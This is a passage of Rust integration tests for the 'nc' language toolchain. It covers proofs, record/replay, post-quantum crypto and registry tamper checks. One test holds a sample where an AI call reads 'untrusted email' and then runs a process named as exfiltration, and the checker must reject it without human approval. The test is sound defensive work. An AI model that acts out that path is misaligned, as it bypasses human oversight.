        String::from_utf8_lossy(&out239.stderr).contains("E239_CLOSURE_CAP_ESCAPE"),
        "stderr: {}",
        String::from_utf8_lossy(&out239.stderr)
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v25_smt_prove_emit_and_verify() {
    let dir = std::env::temp_dir().join(format!("nc_v25_prove_{}", std::process::id()));
    let _ = std::fs::create_dir_all(&dir);

    let f = dir.join("clamp.nc");
    std::fs::write(
        &f,
        r#"mod clamp
pub fn clamp_port(port: i64) -> i64
    pre port >= 0
    post (out) => out >= 1 && out <= 65535
{
    if port < 1 {
        return 1
    }
    if port > 65535 {
        return 65535
    }
    return port
}
fn main() -> i64 { return 0 }
"#,
    )
    .unwrap();

    // 1. Emit SMT-LIB2 proof obligation (works without Z3 installed)
    let smt = Command::new(nc_bin())
        .args(["prove", "--emit-smt2", "--fn", "clamp_port", f.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(smt.status.success(), "stderr:\n{}", String::from_utf8_lossy(&smt.stderr));
    let smt_out = String::from_utf8_lossy(&smt.stdout);
    assert!(smt_out.contains("(declare-const v_port Int)"), "smt:\n{smt_out}");
    assert!(smt_out.contains("(assert (>= v_port 0))"), "smt:\n{smt_out}");
    assert!(smt_out.contains("(ite (< v_port 1) 1 (ite (> v_port 65535) 65535 v_port))"), "smt:\n{smt_out}");
    assert!(smt_out.contains("(assert (not (and (>= __nc_result 1) (<= __nc_result 65535))))"), "smt:\n{smt_out}");
    assert!(smt_out.contains("(check-sat)"));

    // 2. JSON mode (--ai) runs cleanly whether Z3 is installed ("proved") or absent ("skipped")
    let ai = Command::new(nc_bin())
        .args(["prove", "--ai", f.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(ai.status.success(), "stderr:\n{}", String::from_utf8_lossy(&ai.stderr));
    let ai_out = String::from_utf8_lossy(&ai.stdout);
    assert!(ai_out.contains("\"function\":\"clamp_port\""), "ai:\n{ai_out}");
    assert!(ai_out.contains("\"ok\":true"), "ai:\n{ai_out}");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v25_record_replay_uncertain_and_ratchet() {
    let dir = std::env::temp_dir().join(format!("nc_v25_replay_{}", std::process::id()));
    let _ = std::fs::create_dir_all(&dir);

    // 1. Deterministic Record & Replay across Clock, Crypto.Rng, and AI.Infer (0 API cost on replay!)
    let f_rec = dir.join("rec.nc");
    let trace = dir.join("run.ytrace");
    std::fs::write(
        &f_rec,
        r#"mod rec
fn main() -> i64 uses [IO, Clock, Crypto.Rng, AI.Infer] {
    let t: i64 = clock_now_ms()
    let r: u64 = csprng_u64()
    print_i64(t)
    print_u64(r)
    match ai_infer("llama3", "status") {
        Ok(raw) => { print(trust(raw)) }
        Err(e) => { print(e) }
    }
    return 0
}
"#,
    )
    .unwrap();

    let rec_out = Command::new(nc_bin())
        .env("NC_AI_MOCK", "recorded-ai-response-42")
        .args(["run", "--record", trace.to_str().unwrap(), f_rec.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(rec_out.status.success(), "record stderr:\n{}", String::from_utf8_lossy(&rec_out.stderr));
    let rec_stdout = stdout_norm(&rec_out);
    assert!(rec_stdout.contains("recorded-ai-response-42"), "rec:\n{rec_stdout}");

    // Replay WITHOUT NC_AI_MOCK -> must produce byte-identical timestamp, CSPRNG, and AI output!
    let rep_out = Command::new(nc_bin())
        .env_remove("NC_AI_MOCK")
        .args(["replay", trace.to_str().unwrap(), f_rec.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(rep_out.status.success(), "replay stderr:\n{}", String::from_utf8_lossy(&rep_out.stderr));
    assert_eq!(stdout_norm(&rep_out), rec_stdout, "replay output must match recorded run exactly");

    // 2. uncertain[T]: settle() above/below confidence threshold + confidence_of()
    let f_unc = dir.join("unc.nc");
    std::fs::write(
        &f_unc,
        r#"mod unc
fn main() -> i64 uses [IO] {
    let hi: uncertain[str] = uncertain("high-conf", 0.95)
    let lo: uncertain[str] = uncertain("hallucination", 0.40)
    print_bool(confidence_of(hi) > 0.9)
    match settle(hi, 0.85) {
        Some(v) => { print(v) }
        None => { print("fallback") }
    }
    match settle(lo, 0.85) {
        Some(v) => { print(v) }
        None => { print("escalate") }
    }
    return 0
}
"#,
    )
    .unwrap();
    let unc_run = Command::new(nc_bin()).args(["run", f_unc.to_str().unwrap()]).output().unwrap();
    assert!(unc_run.status.success(), "unc stderr:\n{}", String::from_utf8_lossy(&unc_run.stderr));
    assert_eq!(stdout_norm(&unc_run).trim(), "true\nhigh-conf\nescalate");

    // 3. E248_UNCERTAIN_UNHANDLED when passing uncertain[str] directly to print()
    let f_e248 = dir.join("e248.nc");
    std::fs::write(
        &f_e248,
        r#"mod e248
fn main() -> i64 uses [IO] {
    let u: uncertain[str] = uncertain("guess", 0.5)
    print(u)
    return 0
}
"#,
    )
    .unwrap();
    let out248 = Command::new(nc_bin()).args(["check", f_e248.to_str().unwrap()]).output().unwrap();
    assert!(!out248.status.success());
    assert!(
        String::from_utf8_lossy(&out248.stderr).contains("E248_UNCERTAIN_UNHANDLED"),
        "stderr: {}",
        String::from_utf8_lossy(&out248.stderr)
    );

    // 4. E247_CAPABILITY_RATCHET: calling proc_run after ai_infer without Human.Approve
    let f_e247 = dir.join("e247.nc");
    std::fs::write(
        &f_e247,
        r#"mod e247
fn main() -> i64 uses [AI.Infer, Proc] {
    let _ = ai_infer("llama3", "read untrusted email")
    let _ = proc_run("echo exfiltrate")
    return 0
}
"#,
    )
    .unwrap();
    let out247 = Command::new(nc_bin()).args(["check", f_e247.to_str().unwrap()]).output().unwrap();
    assert!(!out247.status.success());
    assert!(
        String::from_utf8_lossy(&out247.stderr).contains("E247_CAPABILITY_RATCHET"),
        "stderr: {}",
        String::from_utf8_lossy(&out247.stderr)
    );

    // 5. Ratchet satisfied when Human.Approve is declared
    let f_ok_ratchet = dir.join("ok_ratchet.nc");
    std::fs::write(
        &f_ok_ratchet,
        r#"mod ok_ratchet
fn main() -> i64 uses [AI.Infer, Proc, Human.Approve] {
    let _ = ai_infer("llama3", "plan deploy")
    if human_approve("exec", "run deploy") {
        let _ = proc_run("echo ok")
    }
    return 0
}
"#,
    )
    .unwrap();
    let out_ok_ratchet = Command::new(nc_bin()).args(["check", f_ok_ratchet.to_str().unwrap()]).output().unwrap();
    assert!(
        out_ok_ratchet.status.success(),
        "ratchet with Human.Approve failed:\n{}",
        String::from_utf8_lossy(&out_ok_ratchet.stderr)
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v25_multi_module_span_no_collision() {
    let dir = std::env::temp_dir().join(format!("nc_span_nocol_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    // Two imported modules with `let` expressions at the exact same (line, col)
    // but distinct types (`f64` vs `struct Boxed`), ensuring `Span.file_id` prevents
    // `TypeInfo.expr_types` collisions during C99 codegen.
    std::fs::write(
        dir.join("a.nc"),
        "mod a\npub fn compute(x: f64) -> f64 {\n    let v: f64 = x + 1.5\n    return v\n}\n",
    )
    .unwrap();
    std::fs::write(
        dir.join("b.nc"),
        "mod b\npub struct Boxed { n: i64 }\npub fn make_box() -> Boxed {\n    let v: Boxed = Boxed { n: 42 }\n    return v\n}\n",
    )
    .unwrap();
    let main_path = dir.join("main.nc");
    std::fs::write(
        &main_path,
        "mod main\nimport a\nimport b\nfn main() -> i64 uses [IO] {\n    let r: f64 = compute(2.0)\n    let bx: Boxed = make_box()\n    print(f64_to_str(r))\n    print_i64(bx.n)\n    return 0\n}\n",
    )
    .unwrap();

    let run = Command::new(nc_bin())
        .args(["run", main_path.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "multi-module span test failed:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(stdout_norm(&run).trim(), "3.5\n42");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v26_sleep_ms_and_pqc_hybrid_kem() {
    let dir = std::env::temp_dir().join(format!("nc_v26_pqc_sleep_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    // 1. sleep_ms without Clock capability must fail with E204_MISSING_CAPABILITY
    let f_no_clock = dir.join("no_clock.nc");
    std::fs::write(
        &f_no_clock,
        r#"mod no_clock
fn main() -> i64 {
    sleep_ms(5)
    return 0
}
"#,
    )
    .unwrap();
    let out_no_clock = Command::new(nc_bin())
        .args(["check", f_no_clock.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!out_no_clock.status.success());
    assert!(
        String::from_utf8_lossy(&out_no_clock.stderr).contains("E204_MISSING_CAPABILITY"),
        "expected E204_MISSING_CAPABILITY, got:\n{}",
        String::from_utf8_lossy(&out_no_clock.stderr)
    );

    // 2. Full runtime test: sleep_ms(5) + hybrid PQC KEM round-trip + malformed ct Err + PQC sign/verify
    let f_ok = dir.join("v26_ok.nc");
    std::fs::write(
        &f_ok,
        r#"mod v26_ok

fn main() -> i64 uses [IO, Clock, Crypto.Rng] {
    let t0: i64 = clock_now_ms()
    sleep_ms(5)
    let t1: i64 = clock_now_ms()
    assert(t1 >= t0)

    let kp: str = pqc_kem_keygen()
    assert_eq(str_len(kp), 129)
    let pk_hex: str = str_slice(kp, 0, 64)
    let sk_hex: str = str_slice(kp, 65, 129)

    let enc: str = pqc_kem_encap(pk_hex)
    assert_eq(str_len(enc), 129)
    let ct_hex: str = str_slice(enc, 0, 64)
    let ss_hex: str = str_slice(enc, 65, 129)

    let decap_ok: res[secret[bytes[32]], str] = pqc_kem_decap(sk_hex, ct_hex)
    match decap_ok {
        Ok(ss_secret) => {
            let ss_plain: bytes[32] = declassify(ss_secret)
            let dec_hex: str = crypto_bytes_to_hex(ss_plain)
            assert(ct_eq(dec_hex, ss_hex))
            print("kem_ok")
        }
        Err(e) => {
            print(e)
            return 1
        }
    }

    let decap_bad: res[secret[bytes[32]], str] = pqc_kem_decap(sk_hex, "not-valid-hex")
    match decap_bad {
        Ok(_) => {
            return 2
        }
        Err(e) => {
            assert_str_eq(e, "invalid ciphertext")
            print("kem_bad_ok")
        }
    }

    let sig: str = pqc_sign(sk_hex, "hello post-quantum nc")
    assert_eq(str_len(sig), 64)
    assert(pqc_verify(pk_hex, "hello post-quantum nc", sig))
    assert(!pqc_verify(pk_hex, "tampered message", sig))
    print("sig_ok")

    return 0
}
"#,
    )
    .unwrap();

    let run = Command::new(nc_bin())
        .args(["run", f_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "v26_ok failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&run.stdout),
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(stdout_norm(&run).trim(), "kem_ok\nkem_bad_ok\nsig_ok");

    let _ = std::fs::remove_dir_all(&dir);
}

// ---- Registry / SemVer integration test helpers (v2.7) ----

fn test_sha256_hex(data: &[u8]) -> String {
    const K: [u32; 64] = [
        0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4,
        0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe,
        0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f,
        0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7,
        0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc,
        0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
        0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116,
        0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
        0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7,
        0xc67178f2,
    ];
    let mut state: [u32; 8] = [
        0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab,
        0x5be0cd19,
    ];
    let mut msg = data.to_vec();
    let bit_len = (data.len() as u64).wrapping_mul(8);
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bit_len.to_be_bytes());
    for chunk in msg.chunks(64) {
        let mut w = [0u32; 64];
        for i in 0..16 {
            w[i] = u32::from_be_bytes([
                chunk[i * 4],
                chunk[i * 4 + 1],
                chunk[i * 4 + 2],
                chunk[i * 4 + 3],
            ]);
        }
        for i in 16..64 {
            let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
            let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16]
                .wrapping_add(s0)
                .wrapping_add(w[i - 7])
                .wrapping_add(s1);
        }
        let [mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut h] = state;
        for i in 0..64 {
            let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
            let ch = (e & f) ^ ((!e) & g);
            let t1 = h
                .wrapping_add(s1)
                .wrapping_add(ch)
                .wrapping_add(K[i])
                .wrapping_add(w[i]);
            let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
            let maj = (a & b) ^ (a & c) ^ (b & c);
            let t2 = s0.wrapping_add(maj);
            h = g;
            g = f;
            f = e;
            e = d.wrapping_add(t1);
            d = c;
            c = b;
            b = a;
            a = t1.wrapping_add(t2);
        }
        state[0] = state[0].wrapping_add(a);
        state[1] = state[1].wrapping_add(b);
        state[2] = state[2].wrapping_add(c);
        state[3] = state[3].wrapping_add(d);
        state[4] = state[4].wrapping_add(e);
        state[5] = state[5].wrapping_add(f);
        state[6] = state[6].wrapping_add(g);
        state[7] = state[7].wrapping_add(h);
    }
    let mut out = String::new();
    for word in state {
        out.push_str(&format!("{:08x}", word));
    }
    out
}

/// Mirrors `pkg::hash_tree(pkg::collect_dir_tree(dir))` for a Git checkout.
fn test_dir_checksum(dir: &std::path::Path) -> String {
    fn walk(base: &std::path::Path, dir: &std::path::Path, out: &mut std::collections::BTreeMap<String, Vec<u8>>) {
        let mut entries: Vec<_> = std::fs::read_dir(dir)
            .unwrap()
            .flatten()
            .map(|e| e.path())
            .collect();
        entries.sort();
        for p in entries {
            if p.file_name().and_then(|s| s.to_str()) == Some(".git") {
                continue;
            }
            let meta = std::fs::symlink_metadata(&p).unwrap();
            if meta.is_dir() {
                walk(base, &p, out);
            } else if meta.is_file() {
                let rel = p
                    .strip_prefix(base)
                    .unwrap()
                    .to_string_lossy()
                    .replace('\\', "/");
                out.insert(rel, std::fs::read(&p).unwrap());
            }
        }
    }
    let mut tree = std::collections::BTreeMap::new();
    walk(dir, dir, &mut tree);
    let mut data = b"nc-dep-tree-v1\n".to_vec();
    for (key, bytes) in tree {
        data.extend_from_slice(key.as_bytes());
        data.push(0);
        data.extend_from_slice(&(bytes.len() as u64).to_le_bytes());
        data.extend_from_slice(&bytes);
    }
    format!("sha256:{}", test_sha256_hex(&data))
}

fn git_cmd(cwd: &std::path::Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .arg("-C")
        .arg(cwd)
        .args(args)
        .env("GIT_TERMINAL_PROMPT", "0")
        .output()
        .expect("run git");
    assert!(
        out.status.success(),
        "git {:?} failed: {}",
        args,
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

fn init_git_repo(dir: &std::path::Path, files: &[(&str, &str)]) -> String {
    use std::fs;
    let _ = fs::remove_dir_all(dir);
    fs::create_dir_all(dir).unwrap();
    git_cmd(dir, &["init", "-q"]);
    git_cmd(dir, &["config", "user.email", "ci@example.invalid"]);
    git_cmd(dir, &["config", "user.name", "Nomancry CI"]);
    git_cmd(dir, &["config", "commit.gpgsign", "false"]);
    git_cmd(dir, &["config", "core.autocrlf", "false"]);
    for (rel, content) in files {
        let p = dir.join(rel);
        if let Some(parent) = p.parent() {
            fs::create_dir_all(parent).unwrap();
        }
        fs::write(p, content).unwrap();
    }
    git_cmd(dir, &["add", "."]);
    git_cmd(dir, &["commit", "-q", "-m", "publish"]);
    git_cmd(dir, &["rev-parse", "HEAD"])
}

fn write_registry_record(
    registry: &std::path::Path,
    name: &str,
    version: &str,
    git_url: &str,
    rev: &str,
    entry: &str,
    checksum: &str,
    deps: &[(&str, &str)],
) {
    use std::fs;
    let dir = registry.join("packages").join(name);
    fs::create_dir_all(&dir).unwrap();
    let mut content = format!(
        "schema = 1\nname = \"{}\"\nversion = \"{}\"\ngit = \"{}\"\nrev = \"{}\"\nentry = \"{}\"\nchecksum = \"{}\"\n",
        name, version, git_url, rev, entry, checksum
    );
    if !deps.is_empty() {
        content.push_str("\n[dependencies]\n");
        for (dep, req) in deps {
            content.push_str(&format!("{} = \"{}\"\n", dep, req));
        }
    }
    fs::write(dir.join(format!("{}.toml", version)), content).unwrap();
}

#[test]
fn v27_registry_transitive_import_offline_and_tamper() {
    use std::fs;

    if Command::new("git").arg("--version").output().is_err() {
        eprintln!("skipping registry test: git is not available on PATH");
        return;
    }

    let dir = std::env::temp_dir().join(format!("nc_registry_trans_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    let registry = dir.join("registry");
    let leaf_repo = dir.join("leaf_src");
    let mid_repo = dir.join("mid_src");
    let project = dir.join("project");
    fs::create_dir_all(&registry).unwrap();
    fs::create_dir_all(&project).unwrap();

    let leaf_rev = init_git_repo(
        &leaf_repo,
        &[
            (
                "nc.toml",
                "[package]\nname = \"leaf\"\nversion = \"1.0.0\"\nentry = \"lib.nc\"\n",
            ),
            (
                "lib.nc",
                "mod leaf\n\npub fn leaf_value() -> i64 {\n    return 40\n}\n",
            ),
        ],
    );
    let mid_rev = init_git_repo(
        &mid_repo,
        &[
            (
                "nc.toml",
                "[package]\nname = \"mid\"\nversion = \"1.0.0\"\nentry = \"lib.nc\"\n\n[dependencies]\nleaf = { version = \"^1.0\" }\n",
            ),
            (
                "lib.nc",
                // `import mid` must resolve to the sibling mid.nc inside this
                // package, not to the root project's dependency alias `mid`.
                "mod mid\n\nimport leaf\nimport mid\n\npub fn mid_value() -> i64 {\n    return leaf_value() + mid_bonus()\n}\n",
            ),
            (
                "mid.nc",
                "mod mid_helper\n\npub fn mid_bonus() -> i64 {\n    return 2\n}\n",
            ),
        ],
    );
    let leaf_url = leaf_repo.to_string_lossy().replace('\\', "/");
    let mid_url = mid_repo.to_string_lossy().replace('\\', "/");
    write_registry_record(
        &registry,
        "leaf",
        "1.0.0",
        &leaf_url,
        &leaf_rev,
        "lib.nc",
        &test_dir_checksum(&leaf_repo),
        &[],
    );
    write_registry_record(
        &registry,
        "mid",
        "1.0.0",
        &mid_url,
        &mid_rev,
        "lib.nc",
        &test_dir_checksum(&mid_repo),
        &[("leaf", "^1.0")],
    );

    fs::write(
        project.join("main.nc"),
        "mod main\n\nimport mid\n\nfn main() uses [IO] {\n    print(i64_to_str(mid_value()))\n}\n",
    )
    .unwrap();
    let manifest = project.join("nc.toml");
    let registry_url = registry.to_string_lossy().replace('\\', "/");
    fs::write(
        &manifest,
        format!(
            "[package]\nname = \"app\"\nversion = \"0.1.0\"\nentry = \"main.nc\"\n\n[dependencies]\nmid = {{ version = \"^1.0\", registry = \"{}\" }}\n",
            registry_url
        ),
    )
    .unwrap();

    // 1. Resolve + fetch transitive graph (local schema=1 test registry requires --allow-unsigned-dev).
    let lock = Command::new(nc_bin())
        .args(["lock", "--allow-unsigned-dev", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        lock.status.success(),
        "registry lock failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&lock.stdout),
        String::from_utf8_lossy(&lock.stderr)
    );
    let lock_text = fs::read_to_string(project.join("nc.lock")).unwrap();
    assert!(lock_text.contains("name = \"mid\""), "lock: {}", lock_text);
    assert!(lock_text.contains("name = \"leaf\""), "lock: {}", lock_text);
    assert!(lock_text.contains("registry = \""), "lock: {}", lock_text);
    assert!(lock_text.contains("dependencies = [\"leaf@^1.0\"]"), "lock: {}", lock_text);

    // 2. Offline check and run execute the transitive package code.
    let check = Command::new(nc_bin())
        .args(["check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        check.status.success(),
        "registry check failed: {}",
        String::from_utf8_lossy(&check.stderr)
    );
    let run = Command::new(nc_bin())
        .args(["run", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "registry run failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&run.stdout),
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(stdout_norm(&run).trim(), "42");

    // 3. Tampering with a cached package is detected offline.
    let leaf_cache = project
        .join(".nc")
        .join("packages")
        .join("leaf")
        .join("1.0.0")
        .join("lib.nc");
    let original = fs::read_to_string(&leaf_cache).unwrap();
    fs::write(&leaf_cache, "mod leaf\n\npub fn leaf_value() -> i64 {\n    return 99\n}\n").unwrap();
    let tampered = Command::new(nc_bin())
        .args(["check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!tampered.status.success());
    assert!(
        String::from_utf8_lossy(&tampered.stderr).contains("E249_PKG_CHECKSUM_MISMATCH"),
        "stderr: {}",
        String::from_utf8_lossy(&tampered.stderr)
    );

    // 4. `nc fetch` restores the verified checkout from the pinned source.
    let fetch = Command::new(nc_bin())
        .args(["fetch", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        fetch.status.success(),
        "fetch failed: {}",
        String::from_utf8_lossy(&fetch.stderr)
    );
    assert_eq!(fs::read_to_string(&leaf_cache).unwrap(), original);

    // 5. Locked commands stay offline even when the registry and sources vanish.
    let _ = fs::remove_dir_all(&registry);
    let _ = fs::remove_dir_all(&leaf_repo);
    let _ = fs::remove_dir_all(&mid_repo);
    let run_offline = Command::new(nc_bin())
        .args(["run", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run_offline.status.success(),
        "offline run failed: {}",
        String::from_utf8_lossy(&run_offline.stderr)
    );
    assert_eq!(stdout_norm(&run_offline).trim(), "42");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn v27_registry_cycle_conflict_and_cap_budget() {
    use std::fs;

    if Command::new("git").arg("--version").output().is_err() {
        eprintln!("skipping registry test: git is not available on PATH");
        return;
    }

    let dir = std::env::temp_dir().join(format!("nc_registry_err_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    let registry = dir.join("registry");
    fs::create_dir_all(&registry).unwrap();

    // Cycle a -> b -> a.
    let a_repo = dir.join("a_src");
    let b_repo = dir.join("b_src");
    let a_rev = init_git_repo(
        &a_repo,
        &[
            (
                "nc.toml",
                "[package]\nname = \"a\"\nversion = \"1.0.0\"\nentry = \"lib.nc\"\n\n[dependencies]\nb = { version = \"^1.0\" }\n",
            ),
            ("lib.nc", "mod a\n\npub fn a() -> i64 {\n    return 1\n}\n"),
        ],
    );
    let b_rev = init_git_repo(
        &b_repo,
        &[
            (
                "nc.toml",
                "[package]\nname = \"b\"\nversion = \"1.0.0\"\nentry = \"lib.nc\"\n\n[dependencies]\na = { version = \"^1.0\" }\n",
            ),
            ("lib.nc", "mod b\n\npub fn b() -> i64 {\n    return 2\n}\n"),
        ],
    );
    write_registry_record(
        &registry,
        "a",
        "1.0.0",
        &a_repo.to_string_lossy().replace('\\', "/"),
        &a_rev,
        "lib.nc",
        &test_dir_checksum(&a_repo),
        &[("b", "^1.0")],
    );
    write_registry_record(
        &registry,
        "b",
        "1.0.0",
        &b_repo.to_string_lossy().replace('\\', "/"),
        &b_rev,
        "lib.nc",
        &test_dir_checksum(&b_repo),
        &[("a", "^1.0")],
    );

    let registry_url = registry.to_string_lossy().replace('\\', "/");
    let cycle_proj = dir.join("cycle_proj");
    fs::create_dir_all(&cycle_proj).unwrap();
    fs::write(cycle_proj.join("main.nc"), "mod main\n\nfn main() -> i64 {\n    return 0\n}\n").unwrap();
    let cycle_manifest = cycle_proj.join("nc.toml");
    fs::write(
        &cycle_manifest,
        format!(
            "[package]\nname = \"cycle\"\nversion = \"0.1.0\"\nentry = \"main.nc\"\n\n[dependencies]\na = {{ version = \"^1.0\", registry = \"{}\" }}\n",
            registry_url
        ),
    )
    .unwrap();
    let cycle = Command::new(nc_bin())
        .args(["lock", "--manifest", cycle_manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!cycle.status.success());
    assert!(
        String::from_utf8_lossy(&cycle.stderr).contains("E251_PKG_SOLVE_FAILED"),
        "stderr: {}",
        String::from_utf8_lossy(&cycle.stderr)
    );
    assert!(
        String::from_utf8_lossy(&cycle.stderr).contains("cycle"),
        "stderr: {}",
        String::from_utf8_lossy(&cycle.stderr)
    );

    // Capability budget on a leaf package uses E214.
    let cap_repo = dir.join("cap_src");
    let cap_rev = init_git_repo(
        &cap_repo,
        &[
            (
                "nc.toml",
                "[package]\nname = \"cap_pkg\"\nversion = \"1.0.0\"\nentry = \"lib.nc\"\n",
            ),
            (
                "lib.nc",
                "mod cap_pkg\n\npub fn talk() -> i64 uses [IO] {\n    print(\"noisy\")\n    return 1\n}\n",
            ),
        ],
    );
    write_registry_record(
        &registry,
        "cap_pkg",
        "1.0.0",
        &cap_repo.to_string_lossy().replace('\\', "/"),
        &cap_rev,
        "lib.nc",
        &test_dir_checksum(&cap_repo),
        &[],
    );
    let cap_proj = dir.join("cap_proj");
    fs::create_dir_all(&cap_proj).unwrap();
    fs::write(cap_proj.join("main.nc"), "mod main\n\nfn main() -> i64 {\n    return 0\n}\n").unwrap();
    let cap_manifest = cap_proj.join("nc.toml");
    fs::write(
        &cap_manifest,
        format!(
            "[package]\nname = \"cap\"\nversion = \"0.1.0\"\nentry = \"main.nc\"\n\n[dependencies]\ncap_pkg = {{ version = \"^1.0\", registry = \"{}\" }}\n\n[dep_caps]\ncap_pkg = [\"FS.Read\"]\n",
            registry_url
        ),
    )
    .unwrap();
    // The local schema=1 test registry is unsigned, so opt in to reach the capability check.
    let cap = Command::new(nc_bin())
        .args(["lock", "--allow-unsigned-dev", "--manifest", cap_manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!cap.status.success());
    assert!(
        String::from_utf8_lossy(&cap.stderr).contains("E214_DEPENDENCY_CAP_EXCEEDED"),
        "stderr: {}",
        String::from_utf8_lossy(&cap.stderr)
    );

    // Invalid SemVer requirement is rejected during manifest parsing.
    let bad_proj = dir.join("bad_proj");
    fs::create_dir_all(&bad_proj).unwrap();
    fs::write(bad_proj.join("main.nc"), "mod main\n\nfn main() -> i64 {\n    return 0\n}\n").unwrap();
    let bad_manifest = bad_proj.join("nc.toml");
    fs::write(
        &bad_manifest,
        format!(
            "[package]\nname = \"bad\"\nversion = \"0.1.0\"\nentry = \"main.nc\"\n\n[dependencies]\na = {{ version = \"not-semver\", registry = \"{}\" }}\n",
            registry_url
        ),
    )
    .unwrap();
    let bad = Command::new(nc_bin())
        .args(["check", "--manifest", bad_manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad.status.success());
    assert!(
        String::from_utf8_lossy(&bad.stderr).contains("E213_INVALID_MANIFEST"),
        "stderr: {}",
        String::from_utf8_lossy(&bad.stderr)
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn v25_pkg_sha256_checksums_and_legacy_lockfile() {
    use std::fs;
    let dir = std::env::temp_dir().join(format!("nc_pkg_sha_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();

    let dep = dir.join("helper.nc");
    fs::write(&dep, "mod helper\n\npub fn add1(x: i64) -> i64 {\n    return x + 1\n}\n").unwrap();
    fs::write(dir.join("main.nc"), "mod main\n\nfn main() -> i64 {\n    return 0\n}\n").unwrap();
    let manifest = dir.join("nc.toml");
    fs::write(
        &manifest,
        "[package]\nname = \"demo\"\nversion = \"0.1.0\"\nentry = \"main.nc\"\n\n[dependencies]\nhelper = \"helper.nc\"\n",
    )
    .unwrap();

    // 1. nc lock writes both the legacy fnv hash and the SHA-256 content checksum
    let gen = Command::new(nc_bin())
        .args(["lock", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(gen.status.success(), "lock failed: {}", String::from_utf8_lossy(&gen.stderr));
    let lock = fs::read_to_string(dir.join("nc.lock")).unwrap();
    assert!(lock.contains("hash = \"fnv1a64:"), "lock: {}", lock);
    assert!(lock.contains("checksum = \"sha256:"), "lock: {}", lock);

    // 2. Clean verify passes
    let ok = Command::new(nc_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(ok.status.success(), "lock --check failed: {}", String::from_utf8_lossy(&ok.stderr));

    // 3. Tampering with the dependency reports E249_PKG_CHECKSUM_MISMATCH
    fs::write(&dep, "mod helper\n\npub fn add1(x: i64) -> i64 {\n    return x + 99\n}\n").unwrap();
    let tampered = Command::new(nc_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!tampered.status.success());
    let stderr = String::from_utf8_lossy(&tampered.stderr);
    assert!(stderr.contains("E249_PKG_CHECKSUM_MISMATCH"), "stderr: {}", stderr);

